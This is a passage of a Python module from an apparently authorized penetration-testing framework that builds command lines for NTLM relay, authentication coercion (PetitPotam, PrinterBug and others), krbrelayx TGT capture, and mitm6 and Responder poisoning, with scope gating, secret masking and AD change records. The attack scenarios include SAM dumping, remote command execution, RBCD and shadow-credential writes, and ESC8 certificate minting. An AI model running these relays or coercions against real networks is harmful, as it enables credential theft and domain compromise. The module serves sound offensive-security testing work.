"""Typed wrappers around impacket's ntlmrelayx and NetExec's coerce_plus: an NTLM relay session.

A relay captures a victim's NTLM authentication (usually coerced out of it) and replays it to a
target to act AS the victim. It is the one operation here with TWO processes and two secret shapes:

  * THE RELAY LISTENER (ntlmrelayx.py -t <uri> ...): long-lived. It uses NO credential of ours — it
    steals the victim's. So there is no secret to reveal or mask on the relay-start side. The
    `scenario` says what to do with a caught auth (dump SAM, write RBCD, mint a cert, ...).
  * THE COERCION TRIGGER (nxc smb <victim> -M coerce_plus -o LISTENER=<us> METHOD=<m>): one-shot,
    and it DOES authenticate to the victim's RPC to trigger it, so it carries exactly one secret and
    is masked like every other authed tool in the suite.

INTERFACES ARE VERIFIED, NOT GUESSED. The ntlmrelayx flags below are taken from its argparse
(fortra/impacket examples/ntlmrelayx.py); the coerce_plus options/methods from the module source
(Pennyw0rth/NetExec nxc/modules/coerce_plus.py). TWO things live in impacket's attacks/ and clients/
modules, not the argparse, and are NOT encoded until fetched and confirmed on the live-verify pass:
  (a) the relay TARGET URI scheme spellings (smb:// ldap:// ldaps:// http:// mssql://) — used below
      but flagged; (b) the per-relay success / SAM-dump / minted-cert LOG LINES — so the loot
      PARSERS are deliberately NOT in this module yet. No parser is written against a format I have
      not read from source.

HYGIENE (same invariant as the rest of the suite, enforced here + reviewed per scenario):
  * A dumped SAM hash or a minted cert/key is depot loot — never the evidence log.
  * An AD-WRITE scenario (RBCD, shadow credentials) leaves STATE in the directory. That is recorded
    as a ChangeRecord (metadata: what/where/when — NOT a secret) so the operator can revert it, and
    a secret the write yields (a minted cert) is separate depot loot. Change-records and the
    teardown story are first-class, built in from the start — a relay that adds an RBCD edge and
    cannot say how to undo it orphans a backdoor.

Like the other modules this is DATA: the spec/request models are the allowlist, every flag a field,
the runner execs the argument vector with no shell.
"""

from __future__ import annotations

import base64
import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, Field, field_validator, model_validator

from ..policy.scope import ActionClass
from . import responder

# A relay (and the coercion that feeds it) forces authentication and can act as the victim: intrusive.
ACTION_CLASS = ActionClass.intrusive

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only; free-form values exempted
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^-@\s\\/:*?\"<>|\x00-\x1f][^@\s\\/:*?\"<>|\x00-\x1f]{0,255}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_SAM = re.compile(r"^[A-Za-z0-9._ -]{1,256}\$?$")          # an account name (user or computer$)
_TEMPLATE = re.compile(r"^[A-Za-z0-9_. -]{1,64}$")         # an AD CS certificate template name
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"
_FIXED_URI_PATH = {                                        # the required URL suffix per web scenario
    # confirmed from ntlmrelayx argparse: --sccm-policies target ends /ccm_system_windowsauth/request;
    # --sccm-dp target ends /sms_dp_smspkg$/Datalib. ADCS web-enrollment path is the well-known certfnsh.
    "adcs_esc8": "/certsrv/certfnsh.asp",
    "sccm_policies": "/ccm_system_windowsauth/request",
    "sccm_dp": "/sms_dp_smspkg$/Datalib",
}


class Scenario(str, Enum):
    """What the listener does with a caught authentication. Value = the stable id stored on the plan."""

    smb_dump = "smb_dump"                # relay to SMB; dump SAM hashes (automatic on an SMB relay)
    smb_exec = "smb_exec"                # relay to SMB; run a command on the target
    ldap_rbcd = "ldap_rbcd"              # relay to LDAP; write RBCD on an object           (AD WRITE)
    ldap_shadowcred = "ldap_shadowcred"  # relay to LDAP; add msDS-KeyCredentialLink (PKINIT)(AD WRITE)
    ldap_dump = "ldap_dump"              # relay to LDAP; dump domain info (LAPS/gMSA/ADCS)
    adcs_esc8 = "adcs_esc8"              # relay to AD CS web enrollment; mint a cert (ESC8)
    # NOTE: no adcs_ces/ESC11 — impacket 0.13.1's ntlmrelayx has a single --adcs (web enrollment,
    # certfnsh.asp) attack and no CES/WSTEP relay flag or module. A fake --adcs-ces flag would just
    # make ntlmrelayx error. CES relay would be a separate tool (e.g. certipy) if ever wanted.
    mssql_query = "mssql_query"          # relay to MSSQL; run a query
    sccm_policies = "sccm_policies"      # relay to SCCM MP; request policy, deobfuscate NAA (CRED-8)
    sccm_dp = "sccm_dp"                  # relay to SCCM DP; loot packages/files (CRED-6)
    # krbrelayx.py in its unconstrained-delegation export mode: with the Kerberos keys of an
    # account trusted for unconstrained delegation, decrypt every incoming AP-REQ that carries a
    # delegated TGT and save it (ccache). A persistent listener like the rest; coercions feed it.
    krbrelayx = "krbrelayx"
    # mitm6: DHCPv6 / Router Advertisement poisoning plus the DNS answers that make Windows hosts
    # authenticate to a relay listener run beside it (-d domains is an allowlist). Not a relay of
    # its own: it is the poisoner that FEEDS the relay stack.
    mitm6 = "mitm6"
    # NOTE (SCCM, per subat0mik/Misconfiguration-Manager): the two scenarios above are ntlmrelayx's
    # only SCCM-NAMED relay modules (sccmpoliciesattack, sccmdpattack). The repo's other relay-based
    # SCCM techniques are generic relays to a site system and are driven with the scenarios already
    # here by pointing relay_target at that host: TAKEOVER-1 = mssql_query at the site DB; TAKEOVER-2
    # /6/7 + ELEVATE-1 = smb_exec/smb_dump at the site DB/SMS provider/passive node; TAKEOVER-3 =
    # adcs_esc8; TAKEOVER-8 = the ldap_* scenarios at the DC. TAKEOVER-5 (relay to the AdminService
    # REST API) has no ntlmrelayx module and is out of scope here.

    # Responder (lgandx/Responder) as a listener of its own: not an NTLM relay. It is run through
    # the same session lifecycle (proposed, approved, stopped, torn down with the kill switch)
    # because it is the same kind of thing: a process that stays up on the runner and answers
    # whatever reaches it. What each mode may answer is in tools/responder.py.
    responder_listen = "responder_listen"    # watch name-resolution requests; answers nothing (PASSIVE)
    responder_capture = "responder_capture"  # capture servers for coerced authentications; no poisoning
    responder_poison = "responder_poison"    # answer LLMNR/NBT-NS/mDNS, for the targets given only


RESPONDER_SCENARIOS: frozenset[Scenario] = frozenset(
    {Scenario.responder_listen, Scenario.responder_capture, Scenario.responder_poison})


# Scenarios that MODIFY Active Directory. One run leaves state behind: it needs a ChangeRecord +
# a teardown/revert story, not just loot hygiene. (The SCCM scenarios here extract/read; a true
# SCCM site takeover would join this set and is not implemented as a relay scenario yet.)
AD_WRITE: frozenset[Scenario] = frozenset({Scenario.ldap_rbcd, Scenario.ldap_shadowcred})

# The relay TARGET URI scheme per scenario. NOTE: the scheme spellings are flagged for live-verify
# (they live in impacket clients/, not the argparse I read); ldaps is preferred for the LDAP set.
_SCHEME: dict[Scenario, str] = {
    Scenario.smb_dump: "smb", Scenario.smb_exec: "smb",
    Scenario.ldap_rbcd: "ldaps", Scenario.ldap_shadowcred: "ldaps", Scenario.ldap_dump: "ldaps",
    Scenario.adcs_esc8: "http",
    Scenario.mssql_query: "mssql",
    Scenario.sccm_policies: "http", Scenario.sccm_dp: "http",
}


class CoercionMethod(str, Enum):
    """coerce_plus METHOD values (verified from the module: prefix-matched pe/pr/d/s/m/all)."""

    petitpotam = "Petitpotam"      # MS-EFSRPC
    printerbug = "Printerbug"      # MS-RPRN
    dfscoerce = "DFSCoerce"        # MS-DFSNM
    shadowcoerce = "ShadowCoerce"  # MS-FSRVP
    mseven = "MSEven"              # MS-EVEN (eventlog)
    all = "All"                    # try every method


def _host(value: str) -> str:
    """An IP address or a hostname (the relay target or coercion victim)."""
    value = value.strip()
    try:
        ipaddress.ip_address(value)
    except ValueError:
        if not _FQDN.match(value.rstrip(".")):
            raise ValueError("expected an IP address or a hostname")
    return value


def _ip(value: str) -> str:
    """A bare IP address (the listener interface the victim is coerced toward)."""
    value = value.strip()
    ipaddress.ip_address(value)  # raises ValueError if not an IP
    return value


# ---- the relay LISTENER (no secret of ours) --------------------------------------------------

class RelayStartSpec(BaseModel):
    """A relay listener to bring up: the target to relay to, the scenario, the interface to bind,
    and the scenario-scoped options. No credential — a relay steals the victim's. relay_target is
    the plan's policy target (scope + egress check it). Persistable as-is (nothing secret)."""

    model_config = ConfigDict(extra="forbid")

    relay_target: str = ""     # host we relay TO (IP/FQDN); the scheme is derived from the scenario.
                               # EMPTY for a Responder scenario, which relays to nothing.
    scenario: Scenario
    listener_ip: str           # local interface the listener binds / the victim is coerced toward
    # Responder scenarios only
    targets: list[str] = Field(default_factory=list)  # addresses/ranges watched (listen, capture)
                                # or answered (poison): the policy targets of the session
    names: list[str] = Field(default_factory=list)    # poison: answer requests for these names only
    wpad: bool = False                               # poison: start the WPAD rogue proxy as well

    # scenario-scoped options (validated against the scenario in _options)
    template: str | None = None          # adcs_esc8: certificate template (else the CA default)
    escalate_user: str | None = None     # ldap_rbcd: grant delegation to this existing account
    add_computer: str | None = None      # ldap_rbcd: computer account to create (password auto-gen)
    shadow_target: str | None = None     # ldap_shadowcred: account to add the key credential to
    command: str | None = None           # smb_exec: command to run on the target
    query: str | None = None             # mssql_query: SQL to run
    # A relay behind a Perch: the active pivot to make a listener_add on, the address ON THE JUMP
    # HOST victims are coerced toward, and that listener's port. listener_ip stays the runner-side
    # address the pivot forwards to.
    pivot_id: str = ""
    pivot_listen_addr: str = ""
    pivot_listen_port: int = 445
    # mitm6: explicit DNS domains it may answer (allowlist, no wildcard) and the bounded life;
    # `targets` are the victim ranges the poisoning is approved for.
    mitm6_domains: list[str] = Field(default_factory=list)
    # krbrelayx (unconstrained-delegation TGT capture): the account trusted for delegation whose
    # Kerberos keys we hold, the salt for a password login (case-sensitive), and how long the
    # listener may stay up before the runner stops it. relay_target is the DC's address (-dc-ip).
    account: str | None = None
    salt: str | None = None
    timeout_s: int = Field(default=600, ge=30, le=3600)
    # For the LDAP targets. An authentication coerced over SMB carries a MIC that a patched
    # directory refuses when it arrives at LDAP; --remove-mic strips it (CVE-2019-1040), which is
    # what The Hacker Recipes' relay page says is usually needed for SMB-to-LDAP. On by default.
    remove_mic: bool = True

    @field_validator("relay_target")
    @classmethod
    def _target(cls, value: str) -> str:
        return _host(value) if value.strip() else ""

    @field_validator("targets")
    @classmethod
    def _targets(cls, value: list[str]) -> list[str]:
        if not 1 <= len(value) <= 64:
            raise ValueError("targets: one to sixty-four addresses or ranges")
        out = []
        for item in value:
            try:
                out.append(str(ipaddress.ip_network(item.strip(), strict=True)))
            except ValueError as exc:
                raise ValueError(f"targets: IPv4 addresses or ranges with no host bits, not {item!r}") from exc
        return list(dict.fromkeys(out))

    @field_validator("names")
    @classmethod
    def _names(cls, value: list[str]) -> list[str]:
        if len(value) > 64:
            raise ValueError("names: at most sixty-four")
        responder.names_list(value)            # raises on anything that is not a plain name
        return list(dict.fromkeys(n.strip().upper() for n in value))

    @field_validator("listener_ip")
    @classmethod
    def _listener(cls, value: str) -> str:
        return _ip(value)

    @field_validator("template")
    @classmethod
    def _template(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _TEMPLATE.match(value):
            raise ValueError("template: an AD CS template name (letters, digits, dot, dash, space)")
        return value

    @field_validator("escalate_user", "shadow_target", "add_computer", "account")
    @classmethod
    def _account(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _SAM.match(value):
            raise ValueError("account: a single sAMAccountName (user or computer$), no control chars")
        return value

    @field_validator("salt")
    @classmethod
    def _salt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or len(value) > 256 or _CONTROL.search(value):
            raise ValueError("salt: the account's Kerberos salt, no control characters")
        return value

    @field_validator("mitm6_domains")
    @classmethod
    def _mitm6_domains(cls, value: list[str]) -> list[str]:
        if len(value) > 8:
            raise ValueError("mitm6_domains: at most eight domains")
        out: list[str] = []
        for domain in value:
            domain = str(domain).strip().rstrip(".").lower()
            try:
                ipaddress.ip_address(domain)
                is_address = True
            except ValueError:
                is_address = False
            if is_address:
                raise ValueError("mitm6_domains: explicit fully qualified domains, not addresses")
            if not domain or "*" in domain or not _FQDN.match(domain) or "." not in domain:
                raise ValueError("mitm6_domains: explicit fully qualified domains (no wildcard), e.g. corp.example")
            if domain in out:
                raise ValueError("each mitm6 domain once")
            out.append(domain)
        return out

    @field_validator("pivot_id")
    @classmethod
    def _pivot_id(cls, value: str) -> str:
        value = value.strip()
        if value and not re.match(r"^[A-Za-z0-9][A-Za-z0-9_-]{2,63}$", value):
            raise ValueError("pivot_id: the id of an active pivot")
        return value

    @field_validator("pivot_listen_addr")
    @classmethod
    def _pivot_addr(cls, value: str) -> str:
        value = value.strip()
        if not value:
            return ""
        try:
            return str(ipaddress.ip_address(value))
        except ValueError:
            raise ValueError("pivot_listen_addr: an address on the jump host (inside the pivot's CIDRs)") from None

    @field_validator("pivot_listen_port")
    @classmethod
    def _pivot_port(cls, value: int) -> int:
        if not 1 <= int(value) <= 65535:
            raise ValueError("pivot_listen_port: 1..65535")
        return int(value)

    @field_validator("command", "query")
    @classmethod
    def _freeform(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or _CONTROL.search(value):
            raise ValueError("must not be empty or contain control characters")
        if len(value) > 4096:
            raise ValueError("too long")
        return value

    @model_validator(mode="after")
    def _options(self) -> RelayStartSpec:
        s = self.scenario
        if s in RESPONDER_SCENARIOS:
            if self.relay_target:
                raise ValueError(f"{s.value} relays to nothing: give targets, not relay_target")
            if not self.targets:
                raise ValueError(f"{s.value} needs targets: the addresses or ranges it is about "
                                 "(the hosts it may answer, for a poisoning session)")
            if s is not Scenario.responder_poison and (self.names or self.wpad):
                raise ValueError("names and wpad are options of responder_poison only")
            return self
        if s is Scenario.krbrelayx:
            # unconstrained-delegation export mode: no relay target URI, but a DC to ask and the
            # delegating account's name; the listener's duration is bounded by timeout_s.
            if self.targets or self.names or self.wpad:
                raise ValueError("targets, names and wpad are options of the Responder scenarios only")
            if not self.relay_target:
                raise ValueError("krbrelayx needs relay_target: the domain controller's address (-dc-ip)")
            if not self.account:
                raise ValueError("krbrelayx needs account: the account trusted for unconstrained delegation")
            for name in ("template", "escalate_user", "add_computer", "shadow_target", "command", "query"):
                if getattr(self, name) is not None:
                    raise ValueError(f"{name} is not an option for scenario krbrelayx")
            return self
        if self.account is not None or self.salt is not None:
            raise ValueError("account and salt are options of scenario krbrelayx")
        if s is Scenario.mitm6:
            # poisoning, not relaying: it answers DHCPv6/DNS on the segment of `targets` for the
            # domains given, and every other scenario option is a mistake. The interface comes from
            # the egress lock; relay_target, when given, is the host it impersonates for Kerberos.
            if not self.targets:
                raise ValueError("mitm6 needs targets: the victim addresses/ranges the poisoning is approved for")
            if not self.mitm6_domains:
                raise ValueError("mitm6 needs mitm6_domains: explicit domains it may answer (no wildcard)")
            if self.names or self.wpad:
                raise ValueError("names and wpad are options of responder_poison only")
            for name in ("template", "escalate_user", "add_computer", "shadow_target", "command", "query",
                         "account", "salt", "pivot_id", "pivot_listen_addr", "pivot_listen_port"):
                value = getattr(self, name)
                if value not in (None, "", 0, 445):
                    raise ValueError(f"{name} is not an option for scenario mitm6")
            return self
        if self.mitm6_domains:
            raise ValueError("mitm6_domains is an option of scenario mitm6")
        if self.timeout_s != 600:
            raise ValueError("timeout_s is an option of scenario krbrelayx or mitm6")
        if self.pivot_id or self.pivot_listen_addr or self.pivot_listen_port != 445:
            if not self.pivot_id or not self.pivot_listen_addr:
                raise ValueError("a relay behind a Perch needs pivot_id and pivot_listen_addr (the jump-host "
                                 "address victims are coerced toward); pivot_listen_port defaults to 445")
            if s is Scenario.krbrelayx:
                raise ValueError("krbrelayx captures tickets; a relay behind a Perch is an NTLM relay scenario")
        if not self.relay_target:
            raise ValueError("relay_target: the host to relay TO is missing")
        if self.targets or self.names or self.wpad:
            raise ValueError("targets, names and wpad are options of the Responder scenarios only")
        if s is Scenario.smb_exec and not self.command:
            raise ValueError("smb_exec needs a command")
        if s is Scenario.mssql_query and not self.query:
            raise ValueError("mssql_query needs a query")
        if s is Scenario.ldap_shadowcred and not self.shadow_target:
            raise ValueError("ldap_shadowcred needs a shadow_target (the account to take over)")
        if s is Scenario.ldap_rbcd and not (self.add_computer or self.escalate_user):
            raise ValueError("ldap_rbcd needs add_computer or escalate_user")
        if s is Scenario.ldap_rbcd and self.add_computer and self.escalate_user:
            raise ValueError("ldap_rbcd: give add_computer OR escalate_user, not both")
        if _SCHEME[s] != "ldaps" and not self.remove_mic:
            raise ValueError("remove_mic is an option for the LDAP targets only")
        # options that do not belong to the chosen scenario are a mistake, not silently ignored
        allowed: dict[Scenario, set[str]] = {
            Scenario.smb_dump: set(),
            Scenario.smb_exec: {"command"},
            Scenario.ldap_rbcd: {"escalate_user", "add_computer"},
            Scenario.ldap_shadowcred: {"shadow_target"},
            Scenario.ldap_dump: set(),
            Scenario.adcs_esc8: {"template"},
            Scenario.mssql_query: {"query"},
            Scenario.sccm_policies: set(),
            Scenario.sccm_dp: set(),
        }
        opt_fields = {"template", "escalate_user", "add_computer",
                      "shadow_target", "command", "query"}
        for name in opt_fields - allowed[s]:
            if getattr(self, name) is not None:
                raise ValueError(f"{name} is not an option for scenario {s.value}")
        return self

    def action_class(self) -> ActionClass:
        if self.scenario is Scenario.responder_listen:
            return ActionClass.passive       # it answers nothing, on any port
        return ACTION_CLASS

    def is_ad_write(self) -> bool:
        return self.scenario in AD_WRITE

    def target_uri(self) -> str:
        """The -t value: scheme (from scenario) + host + any fixed path the scenario requires."""
        if self.scenario in (Scenario.krbrelayx, Scenario.mitm6):
            raise ValueError("this scenario has no relay target URI (krbrelayx captures; mitm6 poisons)")
        scheme = _SCHEME[self.scenario]
        path = _FIXED_URI_PATH.get(self.scenario.value, "")
        return f"{scheme}://{self.relay_target}{path}"


def build_relay_argv(spec: RelayStartSpec, *, output_base: str) -> list[str]:
    """The ntlmrelayx argument vector for a scenario's listener. No secret here (a relay uses the
    victim's auth), so nothing is masked. output_base is a runner-written loot path. The runner
    execs this list (no shell) and keeps the process alive; coercion is a separate call."""
    if spec.scenario in (Scenario.krbrelayx, Scenario.mitm6):
        raise ValueError("krbrelayx and mitm6 are started with their own builders")
    uri = spec.target_uri()
    argv: list[str] = ["ntlmrelayx.py", "-t", uri, "-smb2support", "-of", output_base]

    s = spec.scenario
    if s is Scenario.smb_dump:
        pass                                  # an SMB relay dumps SAM to <host>_samhashes by default
    elif s is Scenario.smb_exec:
        argv += ["-c", spec.command]          # exempt (free-form) below
    elif s is Scenario.ldap_rbcd:
        argv += ["--delegate-access"]
        if spec.escalate_user:
            argv += ["--escalate-user", spec.escalate_user]
        else:
            argv += ["--add-computer", spec.add_computer]   # password auto-generated by ntlmrelayx
    elif s is Scenario.ldap_shadowcred:
        argv += ["--shadow-credentials", "--shadow-target", spec.shadow_target, "--export-type", "PFX"]
    elif s is Scenario.ldap_dump:
        argv += ["--dump-laps", "--dump-gmsa", "--dump-adcs"]
    elif s is Scenario.adcs_esc8:
        argv += ["--adcs"]
        if spec.template:
            argv += ["--template", spec.template]
    elif s is Scenario.mssql_query:
        argv += ["-q", spec.query]            # exempt (free-form) below
    elif s is Scenario.sccm_policies:
        argv += ["--sccm-policies"]
    elif s is Scenario.sccm_dp:
        argv += ["--sccm-dp"]

    if _SCHEME[s] == "ldaps" and spec.remove_mic:
        argv.append("--remove-mic")       # an SMB-coerced login with its MIC is refused at LDAP

    # free-form / structural-but-not-SAFE_ARG values are exempt from the injection guard; everything
    # else must be a plain structural token. (The URI carries :// and the SCCM DP path carries $.)
    exempt = {uri, spec.command, spec.query, spec.template, spec.escalate_user,
              spec.add_computer, spec.shadow_target, output_base}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_relay_command(spec: RelayStartSpec, *, output_base: str = "<lootbase>") -> str:
    """The listener command line for the operator to see. No secret to mask on the relay side."""
    return " ".join(build_relay_argv(spec, output_base=output_base))


# ---- krbrelayx: unconstrained-delegation TGT capture ----------------------------------------

class KrbRelayStartRequest(BaseModel):
    """A krbrelayx listener with the Kerberos keys of the account trusted for unconstrained
    delegation (SECRET). The spec persists the account, salt and duration; the keys live only in
    this request, revealed from the depot at bring-up and never written to the session or log."""

    model_config = ConfigDict(extra="forbid")

    spec: RelayStartSpec
    password: str | None = None
    lm_hash: str | None = None
    nt_hash: str | None = None
    aes_key: str | None = None

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or _CONTROL.search(value):
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("lm_hash", "nt_hash")
    @classmethod
    def _hash(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("a hash is 32 hex characters")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> KrbRelayStartRequest:
        if self.spec.scenario is not Scenario.krbrelayx:
            raise ValueError("a krbrelayx request needs scenario krbrelayx")
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if self.password is not None and not self.spec.salt:
            raise ValueError("a password login needs the account's salt (krbrelayx -s), case-sensitive")
        return self

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


def build_krbrelayx_argv(req: KrbRelayStartRequest, *, output_base: str,
                         mask: bool = False) -> list[str]:
    """The krbrelayx argument vector in export mode (no -t: every delegated TGT is saved to
    output_base). A GNU timeout bounds the listener's life; the runner still kills it on stop or
    the kill switch. mask=True stars the account's key/salt in the command recorded and shown."""
    spec = req.spec
    stars = "********"
    argv = [
        "timeout", str(spec.timeout_s),
        "krbrelayx.py",
        "-ip", spec.listener_ip,
        "-l", output_base,
        "-f", "ccache",
        "-dc-ip", spec.relay_target,
    ]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password, "-s", stars if mask else (spec.salt or "")]
    elif req.nt_hash is not None:
        argv += ["-hashes", stars if mask else req._hashes()]
    else:
        argv += ["-aesKey", stars if mask else (req.aes_key or "")]
    exempt = {output_base, stars, req.password, req.aes_key, spec.salt,
              req._hashes() if req.nt_hash else None}
    exempt.discard(None)  # type: ignore[arg-type]
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_krbrelayx_command(req: KrbRelayStartRequest, *, output_base: str = "<lootbase>") -> str:
    """The listener command for the operator, with the account's key and salt masked."""
    return " ".join(build_krbrelayx_argv(req, output_base=output_base, mask=True))


_KRB_GOT = re.compile(r"Got ticket for (?P<account>[^\s\[]+)@(?P<realm>[^\s\[]+)\s+\[(?P<service>[^\]]+)\]")
_KRB_SAVED = re.compile(r"Saving ticket in (?P<name>\S+\.ccache)")
_KRB_ERR = re.compile(r"^\s*\[-\]\s*(?P<msg>.+?)\s*$")


def parse_krbrelayx(stdout: str) -> dict:
    """krbrelayx's export-mode lines -> {tickets, saved, error}. tickets are METADATA (principal,
    realm, service) only; saved are the .ccache names it wrote (the bytes are the runner's to read
    and base64, never this parser's)."""
    tickets, saved = [], []
    for line in stdout.splitlines():
        got = _KRB_GOT.search(line)
        if got:
            tickets.append({"account": got.group("account"), "realm": got.group("realm"),
                            "service": got.group("service")})
        save = _KRB_SAVED.search(line)
        if save:
            saved.append(save.group("name"))
    error = next((match.group("msg") for match in (_KRB_ERR.match(line.strip()) for line in stdout.splitlines())
                  if match), None)
    return {"tickets": tickets, "saved": saved, "error": error}


# ---- mitm6: DHCPv6 / RA poisoning that feeds the relay stack ---------------------------------

def build_mitm6_argv(spec: RelayStartSpec, *, interface: str) -> list[str]:
    """The mitm6 argument vector: the interface from the egress lock, the attacker address on it,
    one -d allowlist per domain (no wildcard), the first domain as the DNS search domain, and -v
    so the runner's drain sees what it answered. `timeout` bounds the session; relay_stop kills it
    sooner. It relays nothing itself: a relay listener beside it (ntlmrelayx -6 -wh ...) receives
    the authentications the poisoned hosts send."""
    if spec.scenario is not Scenario.mitm6:
        raise ValueError("build_mitm6_argv is for scenario mitm6")
    if not spec.mitm6_domains:
        raise ValueError("mitm6 needs at least one domain")
    argv = ["timeout", str(spec.timeout_s), "mitm6", "-i", interface, "-v"]
    argv += ["-4" if len(spec.listener_ip.split(".")) == 4 else "-6", spec.listener_ip]
    for domain in spec.mitm6_domains:
        argv += ["-d", domain]
    argv += ["-l", spec.mitm6_domains[0]]
    if spec.relay_target:
        argv += ["-r", spec.relay_target]
    exempt = {interface, spec.listener_ip, spec.relay_target, *spec.mitm6_domains}
    exempt.discard("")  # type: ignore[arg-type]
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_mitm6_command(spec: RelayStartSpec, *, interface: str = "<egress-iface>") -> str:
    return " ".join(build_mitm6_argv(spec, interface=interface))


def ticket_name_parts(name: str) -> tuple[str, str]:
    """The account and realm krbrelayx encoded in a saved ccache's name (`user@REALM_service...`).
    Falls back to ('', '') when the name does not carry them; the metadata is then the stdout's."""
    stem = name[:-len(".ccache")] if name.lower().endswith(".ccache") else name
    who = stem.split("_", 1)[0]
    account, _, realm = who.partition("@")
    return account, realm


# ---- the COERCION trigger (one secret of ours, masked) ---------------------------------------

class CoerceRequest(BaseModel):
    """A runnable coercion: the victim to trigger, the listener to point it at, the method, and the
    account used to reach the victim's RPC (exactly one secret). This is a separate intrusive act at
    a separate target (the victim), gated per fire against current scope — never grandfathered by the
    relay's own approval."""

    model_config = ConfigDict(extra="forbid")

    victim: str
    listener_ip: str
    listener_port: int = 0     # 0: the tool's default port; a Perch listener names its own
    method: CoercionMethod = CoercionMethod.all
    domain: str
    username: str
    # exactly one secret (the triggering account)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None

    @field_validator("listener_port")
    @classmethod
    def _listener_port(cls, value: int) -> int:
        if not 0 <= int(value) <= 65535:
            raise ValueError("listener_port: 0 (the default) or 1..65535")
        return int(value)

    @field_validator("victim")
    @classmethod
    def _victim(cls, value: str) -> str:
        return _host(value)

    @field_validator("listener_ip")
    @classmethod
    def _listener(cls, value: str) -> str:
        return _ip(value)

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _one_secret(self) -> CoerceRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class CoerceSpec(BaseModel):
    """The persistable part of a coercion: everything but the secret. Names a depot credential; the
    engine reveals it at fire time and calls to_request(). victim is the policy target for the fire."""

    model_config = ConfigDict(extra="forbid")

    victim: str
    listener_ip: str
    listener_port: int = 0
    method: CoercionMethod = CoercionMethod.all
    domain: str
    username: str
    credential_id: str

    _victim = field_validator("victim")(CoerceRequest._victim.__func__)
    _listener = field_validator("listener_ip")(CoerceRequest._listener.__func__)
    _domain = field_validator("domain")(CoerceRequest._domain.__func__)
    _username = field_validator("username")(CoerceRequest._username.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> CoerceRequest:
        return CoerceRequest(
            victim=self.victim, listener_ip=self.listener_ip, listener_port=self.listener_port,
            method=self.method, domain=self.domain, username=self.username, **secret,
        )


def build_coerce_argv(req: CoerceRequest, *, mask: bool = False) -> list[str]:
    """The nxc coerce_plus argument vector. mask=True stars the triggering secret. The runner execs
    this list (no shell). LISTENER points the victim at our listener; METHOD picks the coercion."""
    stars = "********"
    argv = ["nxc", "smb", req.victim, "-u", req.username, "-d", req.domain]
    if req.password is not None:
